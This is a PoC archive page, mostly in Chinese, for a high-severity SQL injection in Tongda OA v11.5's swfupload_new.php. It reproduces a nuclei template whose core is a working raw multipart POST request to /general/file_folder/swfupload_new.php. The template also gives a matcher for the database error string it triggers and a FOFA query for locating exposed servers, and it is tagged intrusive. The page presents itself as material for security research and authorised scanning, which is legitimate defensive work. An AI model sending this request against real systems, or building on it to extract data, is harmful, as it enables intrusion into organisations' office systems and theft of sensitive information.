---
title: 'tongda-oa-swfupload-sqli: Tongda OA v11.5 swfupload_new.php - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: 通达
product: tongda-oa-swfupload-sqli
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/tongda/tongda-oa-swfupload-sqli.yaml
biupoc_url: https://poc.biu.life/ti/hB-GJ2olVEz0S0G6NfclHz3q-oT-LqxfCvsFhNTbykfbLtvc4rNo5G0OgDi-ALr2kZtD5XBn0p5OsjAShj4qnmU38cUIqs9caSbeHZ1XYjac2lDC4nZhMQ
references:
- https://peiqi.wgpsec.org/wiki/oa/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v11.5%20swfupload_new.php%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/%E9%80%9A%E8%BE%BEoa/%E9%80%9A%E8%BE%BEoa%2011.5%20sql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E/
- https://github.com/SleepingBag945/dddd
- https://vuldb.com/?id.282671
- https://github.com/Co5mos/nuclei-tps/blob/main/http/vulnerabilities/tongda/tongda-oa-action-upload-file-upload.yaml
- https://wenku.csdn.net/column/7aj8nw7kqh
---

# tongda-oa-swfupload-sqli: Tongda OA v11.5 swfupload_new.php - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/hB-GJ2olVEz0S0G6NfclHz3q-oT-LqxfCvsFhNTbykfbLtvc4rNo5G0OgDi-ALr2kZtD5XBn0p5OsjAShj4qnmU38cUIqs9caSbeHZ1XYjac2lDC4nZhMQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：tongda-oa-swfupload-sqli
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is a SQL injection vulnerability in the swfupload_new.php file of Tongda OA v11.5. An attacker can obtain sensitive information of the server through the vulnerability.

## PoC

```yaml
id: tongda-oa-swfupload-sqli

info:
  name: Tongda OA v11.5 swfupload_new.php - SQL Injection
  author: SleepingBag945
  severity: high
  description: |
    There is a SQL injection vulnerability in the swfupload_new.php file of Tongda OA v11.5. An attacker can obtain sensitive information of the server through the vulnerability.
  reference:
    - http://wiki.peiqi.tech/wiki/oa/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v11.5%20swfupload_new.php%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
    - https://github.com/zan8in/afrog/blob/main/v2/pocs/afrog-pocs/vulnerability/tongda-swfupload-new-sql-inject.yaml
  classification:
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 1
    fofa-query: app="TDXK-通达OA"
  tags: tongda,sqli,intrusive,vuln

http:
  - raw:
      - |
        POST /general/file_folder/swfupload_new.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: multipart/form-data; boundary=----------GFioQpMK0vv2
        Accept-Encoding: gzip

        ------------GFioQpMK0vv2
        Content-Disposition: form-data; name="ATTACHMENT_ID"

        1
        ------------GFioQpMK0vv2
        Content-Disposition: form-data; name="ATTACHMENT_NAME"

        1
        ------------GFioQpMK0vv2
        Content-Disposition: form-data; name="FILE_SORT"

        2
        ------------GFioQpMK0vv2
        Content-Disposition: form-data; name="SORT_ID"

        ------------GFioQpMK0vv2--

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "insert into FILE_CONTENT("

      - type: status
        status:
          - 200
# digest: 4a0a0047304502200fba4c83ba2af11f027e9059bab77db244b9cfca6b3631666d507010a78b78a7022100c420b4a3e033d83b8fcdd99d518e16a7b676cd82ea4da17cd66d8a4f2084e223:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_tongda-oa-swfupload-sqli-tongda-oa-v11-5-swfupload-new-php-sql-injection.yaml`](../../pocs/2025/2025_tongda-oa-swfupload-sqli-tongda-oa-v11-5-swfupload-new-php-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/tongda/tongda-oa-swfupload-sqli.yaml
- https://peiqi.wgpsec.org/wiki/oa/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v11.5%20swfupload_new.php%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/%E9%80%9A%E8%BE%BEoa/%E9%80%9A%E8%BE%BEoa%2011.5%20sql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E/
- https://github.com/SleepingBag945/dddd
- https://vuldb.com/?id.282671
- https://github.com/Co5mos/nuclei-tps/blob/main/http/vulnerabilities/tongda/tongda-oa-action-upload-file-upload.yaml
- https://wenku.csdn.net/column/7aj8nw7kqh
